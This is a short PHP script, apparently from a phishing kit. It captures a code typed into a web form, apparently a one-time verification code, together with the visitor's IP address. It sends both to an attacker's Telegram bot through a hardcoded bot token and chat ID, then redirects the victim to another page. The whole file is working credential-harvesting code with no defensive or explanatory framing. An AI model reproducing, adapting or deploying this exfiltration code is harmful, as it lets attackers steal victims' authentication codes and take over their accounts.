<?php
$ip = getenv("REMOTE_ADDR");
$message .= "----------NO----------\n";
$message .= "EGANSCODE   : ".$_POST['code']."\n";
$message .= "-------------------\n";
$message .= "IP: ".$ip."\n";
$message .= "-----------------------\n";

$token = "8364044378:AAFJhK5QfcB7--EpxW5Jafmzhx0oLd5G01A";
$data = [
    'text' => $message,
    'chat_id' => '-4873956773'
];
file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($data) );


header("Location: re.php");?>
?>
